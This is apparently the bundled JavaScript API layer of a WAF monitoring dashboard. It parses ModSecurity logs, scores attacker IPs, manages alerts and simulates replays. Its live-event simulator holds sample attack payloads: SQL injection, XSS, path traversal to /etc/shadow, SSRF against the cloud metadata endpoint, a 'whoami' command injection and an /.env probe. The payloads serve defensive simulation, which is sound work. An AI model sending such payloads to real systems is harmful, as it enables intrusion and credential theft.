  const ipMatch = line.match(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/);
  if (!ipMatch) return null;
  const clientIp = ipMatch[1];
  const methodMatch = line.match(/(GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS)/i);
  const method = (methodMatch ? methodMatch[1] : "GET").toUpperCase();
  const uriMatch = line.match(/(?:\s|\")(\/[^\s\?"]*)(\?[^\s"]*)?/);
  const uri = uriMatch ? uriMatch[1] : "/";
  const queryString = uriMatch && uriMatch[2] ? uriMatch[2].substring(1) : "";
  const classification = classifyRequest(
    method,
    uri,
    queryString,
    { "User-Agent": "ModSecurity/3.0 Log" },
    line,
    403
  );
  return {
    id: `gen-${Date.now()}-${index}`,
    timestamp: (/* @__PURE__ */ new Date()).toISOString(),
    clientIp,
    method,
    uri,
    queryString,
    headers: { "User-Agent": "ModSecurity/3.0 WAF Engine" },
    requestBody: line,
    statusCode: 403,
    action: "BLOCKED",
    responseSize: 1024,
    userAgent: "ModSecurity WAF",
    attackCategory: classification.attackCategory,
    attackType: classification.attackType,
    severity: classification.severity,
    riskScore: classification.riskScore,
    matchedRules: classification.matchedRules,
    logFormat: "ModSecurity"
  };
}
function parseApacheDate(str) {
  try {
    const parts = str.split(/[:\s\/]/);
    if (parts.length >= 6) {
      const day = parts[0];
      const month = parts[1];
      const year = parts[2];
      const hour = parts[3];
      const min = parts[4];
      const sec = parts[5];
      const d = /* @__PURE__ */ new Date(`${month} ${day}, ${year} ${hour}:${min}:${sec} UTC`);
      if (!isNaN(d.getTime())) return d.toISOString();
    }
  } catch {
  }
  return (/* @__PURE__ */ new Date()).toISOString();
}

// src/services/api.ts
var ApiError = class extends Error {
  constructor(message, kind = "unknown") {
    super(message);
    this.name = "ApiError";
    this.kind = kind;
  }
};
var STORAGE_KEY_LOGS = "sentinelwatch_logs_v1";
var STORAGE_KEY_IPS = "sentinelwatch_ips_v1";
var STORAGE_KEY_RULES = "sentinelwatch_rules_v1";
var STORAGE_KEY_ALERTS = "sentinelwatch_alerts_v1";
function getStoredData(key, defaultData) {
  try {
    const raw = localStorage.getItem(key);
    if (raw) return JSON.parse(raw);
  } catch {
  }
  return defaultData;
}
function setStoredData(key, data) {
  try {
    localStorage.setItem(key, JSON.stringify(data));
  } catch {
  }
}
var logsState = getStoredData(STORAGE_KEY_LOGS, INITIAL_SAMPLE_LOGS);
var ipsState = getStoredData(STORAGE_KEY_IPS, INITIAL_IP_PROFILES);
var rulesState = getStoredData(STORAGE_KEY_RULES, INITIAL_ALERT_RULES);
var alertsState = getStoredData(
  STORAGE_KEY_ALERTS,
  INITIAL_TRIGGERED_ALERTS
);
function recalculateIpProfiles() {
  const ipMap = /* @__PURE__ */ new Map();
  for (const log of logsState) {
    const existing = ipMap.get(log.clientIp) || {
      ip: log.clientIp,
      country: log.country || "Unknown",
      countryCode: log.countryCode || "XX",
      city: log.city || "Unknown",
      isp: log.isp || "Unknown Provider",
      asn: log.asn || "AS0",
      riskScore: 0,
      totalRequests: 0,
      blockedRequests: 0,
      attackCount: 0,
      firstSeen: log.timestamp,
      lastSeen: log.timestamp,
      categories: [],
      threatTags: [],
      status: "ACTIVE_ATTACKER"
    };
    existing.totalRequests = (existing.totalRequests || 0) + 1;
    if (log.action === "BLOCKED") {
      existing.blockedRequests = (existing.blockedRequests || 0) + 1;
    }
    if (log.attackCategory !== "Benign") {
      existing.attackCount = (existing.attackCount || 0) + 1;
      if (!existing.categories?.includes(log.attackCategory)) {
        existing.categories?.push(log.attackCategory);
      }
    }
    if (new Date(log.timestamp).getTime() < new Date(existing.firstSeen || log.timestamp).getTime()) {
      existing.firstSeen = log.timestamp;
    }
    if (new Date(log.timestamp).getTime() > new Date(existing.lastSeen || log.timestamp).getTime()) {
      existing.lastSeen = log.timestamp;
    }
    const baseRisk = Math.max(existing.riskScore || 0, log.riskScore);
    existing.riskScore = Math.min(
      100,
      baseRisk + (existing.attackCount || 0) * 2
    );
    ipMap.set(log.clientIp, existing);
  }
  const updatedIps = Array.from(ipMap.values()).map((p) => {
    const savedProfile = ipsState.find((prev) => prev.ip === p.ip);
    const tags = p.threatTags || [];
    if (p.categories?.includes("SQLi")) tags.push("SQLi Payload Vector");
    if (p.categories?.includes("SSRF")) tags.push("Cloud IMDS Target");
    if (p.categories?.includes("Command Injection")) tags.push("RCE Threat");
    if ((p.attackCount || 0) > 10) tags.push("High Velocity Source");
    return {
      ip: p.ip,
      country: p.country || savedProfile?.country || "Unknown",
      countryCode: p.countryCode || savedProfile?.countryCode || "XX",
      city: p.city || savedProfile?.city || "Unknown",
      isp: p.isp || savedProfile?.isp || "Unknown ISP",
      asn: p.asn || savedProfile?.asn || "AS0",
      riskScore: p.riskScore ?? 0,
      totalRequests: p.totalRequests ?? 0,
      blockedRequests: p.blockedRequests ?? 0,
      attackCount: p.attackCount ?? 0,
      firstSeen: p.firstSeen || (/* @__PURE__ */ new Date()).toISOString(),
      lastSeen: p.lastSeen || (/* @__PURE__ */ new Date()).toISOString(),
      categories: p.categories || ["SQLi"],
      threatTags: Array.from(new Set(tags)),
      status: savedProfile?.status || (p.riskScore > 80 ? "ACTIVE_ATTACKER" : "INVESTIGATING")
    };
  });
  ipsState = updatedIps;
  setStoredData(STORAGE_KEY_IPS, ipsState);
  return updatedIps;
}
ipsState = recalculateIpProfiles();
var api = {
  /**
   * Get log events with optional filtering
   */
  async getLogs(filters) {
    let result = [...logsState];
    const sortNewestFirst = (events) => events.sort(
      (a, b) => new Date(b.timestamp).getTime() - new Date(a.timestamp).getTime()
    );
    if (!filters) return sortNewestFirst(result);
    if (filters.searchQuery) {
      const q = filters.searchQuery.toLowerCase();
      result = result.filter(
        (e) => e.clientIp.toLowerCase().includes(q) || e.uri.toLowerCase().includes(q) || e.queryString.toLowerCase().includes(q) || e.requestBody.toLowerCase().includes(q) || e.userAgent.toLowerCase().includes(q) || e.attackCategory.toLowerCase().includes(q) || e.matchedRules.some((r) => r.ruleMessage.toLowerCase().includes(q))
      );
    }
    if (filters.category && filters.category !== "ALL") {
      result = result.filter((e) => e.attackCategory === filters.category);
    }
    if (filters.severity && filters.severity !== "ALL") {
      result = result.filter((e) => e.severity === filters.severity);
    }
    if (filters.action && filters.action !== "ALL") {
      result = result.filter((e) => e.action === filters.action);
    }
    if (filters.ipFilter) {
      result = result.filter((e) => e.clientIp === filters.ipFilter);
    }
    if (filters.dateRange && filters.dateRange !== "ALL") {
      const now = Date.now();
      let ms = 3600 * 1e3 * 24;
      if (filters.dateRange === "1H") ms = 3600 * 1e3;
      if (filters.dateRange === "7D") ms = 3600 * 1e3 * 24 * 7;
      result = result.filter(
        (e) => new Date(e.timestamp).getTime() >= now - ms
      );
    }
    return sortNewestFirst(result);
  },
  /**
   * Parse and ingest WAF log file content
   */
  async ingestLogFile(content, filename) {
    const parsedEvents = parseWafLogFile(content, filename);
    if (parsedEvents.length === 0) {
      throw new ApiError(
        "No valid WAF log entries could be parsed from the uploaded file.",
        "validation"
      );
    }
    logsState = [...parsedEvents, ...logsState];
    setStoredData(STORAGE_KEY_LOGS, logsState);
    recalculateIpProfiles();
    return parsedEvents;
  },
  /**
   * Reset logs to initial sample dataset
   */
  async resetToSampleLogs() {
    logsState = [...INITIAL_SAMPLE_LOGS];
    ipsState = [...INITIAL_IP_PROFILES];
    rulesState = [...INITIAL_ALERT_RULES];
    alertsState = [...INITIAL_TRIGGERED_ALERTS];
    ipsState = recalculateIpProfiles();
    setStoredData(STORAGE_KEY_LOGS, logsState);
    setStoredData(STORAGE_KEY_IPS, ipsState);
    setStoredData(STORAGE_KEY_RULES, rulesState);
    setStoredData(STORAGE_KEY_ALERTS, alertsState);
    return logsState;
  },
  /**
   * Get all IP Threat Profiles
   */
  async getIpProfiles() {
    return [...ipsState].sort((a, b) => b.riskScore - a.riskScore);
  },
  /**
   * Update IP status (e.g. Block / Whitelist)
   */
  async updateIpStatus(ip, status) {
    const index = ipsState.findIndex((p) => p.ip === ip);
    if (index !== -1) {
      ipsState[index] = { ...ipsState[index], status };
    } else {
      ipsState.push({
        ip,
        country: "Unknown",
        countryCode: "XX",
        city: "Unknown",
        isp: "Unknown",
        asn: "AS0",
        riskScore: 75,
        totalRequests: 1,
        blockedRequests: 1,
        attackCount: 1,
        firstSeen: (/* @__PURE__ */ new Date()).toISOString(),
        lastSeen: (/* @__PURE__ */ new Date()).toISOString(),
        categories: ["SQLi"],
        threatTags: ["Manual Status Override"],
        status
      });
    }
    setStoredData(STORAGE_KEY_IPS, ipsState);
    return ipsState.find((p) => p.ip === ip);
  },
  /**
   * Get Alert Rules
   */
  async getAlertRules() {
    return [...rulesState];
  },
  /**
   * Create new Alert Rule
   */
  async createAlertRule(rule) {
    const newRule = {
      ...rule,
      id: `rule-${Date.now()}`,
      triggerCount: 0,
      createdDate: (/* @__PURE__ */ new Date()).toISOString().split("T")[0]
    };
    rulesState.unshift(newRule);
    setStoredData(STORAGE_KEY_RULES, rulesState);
    return newRule;
  },
  /**
   * Toggle Alert Rule enabled
   */
  async toggleAlertRule(id) {
    rulesState = rulesState.map(
      (r) => r.id === id ? { ...r, enabled: !r.enabled } : r
    );
    setStoredData(STORAGE_KEY_RULES, rulesState);
    return rulesState;
  },
  /**
   * Get Triggered Alerts
   */
  async getTriggeredAlerts() {
    return [...alertsState].sort(
      (a, b) => new Date(b.triggeredAt).getTime() - new Date(a.triggeredAt).getTime()
    );
  },
  /**
   * Update Triggered Alert Status
   */
  async updateAlertStatus(id, status, notes) {
    alertsState = alertsState.map(
      (a) => a.id === id ? { ...a, status, notes: notes || a.notes } : a
    );
    setStoredData(STORAGE_KEY_ALERTS, alertsState);
    return alertsState;
  },
  /**
   * Replay Attack Payload in Sandbox
   */
  async replayAttack(request) {
    const startTime = performance.now();
    const classification = classifyRequest(
      request.method,
      request.uri,
      "",
      request.headers,
      request.body,
      403
    );
    const isBlocked = classification.riskScore >= 50;
    const executionTimeMs = Math.round((performance.now() - startTime) * 10) / 10 + 1.2;
    const simulatedResponseHeaders = {
      Server: "SentinelWatch-WAF/3.2.0 (Cloud Run)",
      "X-WAF-Rule-Match": classification.matchedRules.map((r) => r.ruleId).join(", ") || "NONE",
      "X-WAF-Risk-Score": `${classification.riskScore}/100`,
      "Content-Type": isBlocked ? "text/html; charset=utf-8" : "application/json"
    };
    const simulatedResponseBody = isBlocked ? `<!DOCTYPE html>
<html>
<head><title>403 Forbidden - SentinelWatch WAF</title></head>
<body style="font-family:sans-serif; background:#0f172a; color:#f8fafc; padding:40px;">
  <h1 style="color:#ef4444;">\u{1F6E1}\uFE0F 403 Forbidden - WAF Mitigation Enforced</h1>
  <p>Your request was flagged and blocked by SentinelWatch Web Application Firewall.</p>
  <hr style="border-color:#334155; margin:20px 0;">
  <ul>
    <li><strong>Client IP:</strong> ${request.clientIp || "127.0.0.1"}</li>
    <li><strong>Attack Vector:</strong> ${classification.attackCategory}</li>
    <li><strong>Risk Score:</strong> ${classification.riskScore}/100</li>
    <li><strong>Rules Triggered:</strong> ${classification.matchedRules.map((r) => `${r.ruleId} (${r.ruleMessage})`).join("; ") || "None"}</li>
  </ul>
</body>
</html>` : `{
  "status": "success",
  "message": "Request processed by backend web server",
  "waf_verdict": "ALLOWED",
  "risk_score": ${classification.riskScore}
}`;
    return {
      blocked: isBlocked,
      statusCode: isBlocked ? 403 : 200,
      action: isBlocked ? "BLOCKED" : "ALLOWED",
      matchedRules: classification.matchedRules,
      attackCategory: classification.attackCategory,
      attackType: classification.attackType,
      riskScore: classification.riskScore,
      simulatedResponseHeaders,
      simulatedResponseBody,
      executionTimeMs
    };
  },
  /**
   * Live Attack Generator for realistic real-time simulation
   */
  async generateLiveSimulatedEvent() {
    const attackTemplates = [
      {
        ip: "185.220.101.5",
        method: "POST",
        uri: "/api/v1/auth/login",
        body: `{"user":"' UNION SELECT null,version(),user()--","pass":"123"}`,
        category: "SQLi",
        country: "Germany",
        code: "DE"
      },
      {
        ip: "103.251.167.12",
        method: "GET",
        uri: "/search",
        queryString: "q=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E",
        body: "",
        category: "XSS",
        country: "Vietnam",
        code: "VN"
      },
      {
        ip: "45.154.255.88",
        method: "GET",
        uri: "/api/files/download",
        queryString: "file=..%2f..%2f..%2f..%2fetc%2fshadow",
        body: "",
        category: "Path Traversal",
        country: "Russia",
        code: "RU"
      },
      {
        ip: "198.51.100.42",
        method: "POST",
        uri: "/api/v1/preview",
        body: '{"url":"http://169.254.169.254/computeMetadata/v1/"}',
        category: "SSRF",
        country: "United States",
        code: "US"
      },
      {
        ip: "91.240.118.172",
        method: "POST",
        uri: "/tools/ping",
        body: "ip=8.8.8.8%20%7C%20whoami",
        category: "Command Injection",
        country: "Netherlands",
        code: "NL"
      },
      {
        ip: "194.26.29.110",
        method: "GET",
        uri: "/.env",
        queryString: "",
        body: "",
        category: "Scanner / Bot",
        country: "China",
        code: "CN"
      }
    ];
    const template = attackTemplates[Math.floor(Math.random() * attackTemplates.length)];
    const classification = classifyRequest(
      template.method,
      template.uri,
      template.queryString || "",
      { "User-Agent": "Mozilla/5.0 SentinelWatch Live Engine" },
      template.body,
      403
    );
    const newEvent = {
      id: `live-${Date.now()}-${Math.floor(Math.random() * 1e3)}`,
      timestamp: (/* @__PURE__ */ new Date()).toISOString(),
      clientIp: template.ip,
      method: template.method,
      uri: template.uri,
      queryString: template.queryString || "",
      headers: {
        "User-Agent": "SentinelWatch Live Attack Simulator",
        Host: "api.sentinelwatch.io"
      },
      requestBody: template.body,
      statusCode: 403,
      action: "BLOCKED",
      responseSize: 512,
      userAgent: "SentinelWatch Live Attack Simulator",
      attackCategory: classification.attackCategory,
      attackType: classification.attackType,
      severity: classification.severity,
      riskScore: classification.riskScore,
      matchedRules: classification.matchedRules,
      country: template.country,
      countryCode: template.code,
      logFormat: "ModSecurity"
    };
    logsState.unshift(newEvent);
    if (logsState.length > 200) logsState.pop();
    setStoredData(STORAGE_KEY_LOGS, logsState);
    recalculateIpProfiles();
    return newEvent;
  },
  /**
   * Request AI Security Analysis via Gemini. Returns the generated text.
   */
  async getAiAnalysis(logEvent) {
    return (await requestAiAnalysis(logEvent)).text;
  },
  /**
   * Like {@link getAiAnalysis} but also reports whether the text came from
   * the Gemini proxy or the built-in local fallback engine.
   */
  async getAiAnalysisWithSource(logEvent) {
    return requestAiAnalysis(logEvent);
  }
};
async function requestAiAnalysis(logEvent) {
  try {
    const response = await fetch("/api/gemini/analyze", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ logEvent })
    });
    if (response.ok) {
      const data = await response.json();
      if (data.analysis) return { text: data.analysis, source: "gemini" };
    }
  } catch {
  }
  return { text: localThreatAnalysis(logEvent), source: "fallback" };
}
function localThreatAnalysis(logEvent) {
  return `### \u{1F6E1}\uFE0F SentinelWatch AI Triage Analysis
**Incident Target:** \`${logEvent.uri}\` (${logEvent.method})
**Attacker IP:** \`${logEvent.clientIp}\` (${logEvent.country || "Unknown Location"})
**Classification:** **${logEvent.attackCategory}** (${logEvent.severity} Severity)

#### 1. Attacker Intent & Mechanism
The attacker attempted an exploit using **${logEvent.attackCategory}** techniques. The payload contained flagged patterns:
\`\`\`text
${logEvent.requestBody || logEvent.queryString || logEvent.uri}
\`\`\`
WAF Core Rule \`${logEvent.matchedRules[0]?.ruleId || "942100"}\` correctly identified this attempt and issued an edge **403 Forbidden BLOCKED** response.

#### 2. Root Cause & Impact
- **Vulnerability Surface:** Endpoint \`${logEvent.uri}\` may be susceptible if backend input sanitization or parameterized database queries are omitted.
- **Data Risk:** High potential for unauthorized data exfiltration, account takeover, or arbitrary command execution if WAF protection were bypassed.

#### 3. Recommended Immediate Action
1. Enforce permanent Firewall Network ACL block on source IP \`${logEvent.clientIp}\`.
2. Inspect server code handling parameter \`${logEvent.matchedRules[0]?.matchedParameter || "input"}\` to ensure strict type validation and prepared statements.
3. Verify that zero data was exfiltrated during prior requests from this IP subnet.`;
}
export {
  ApiError,
  api
};
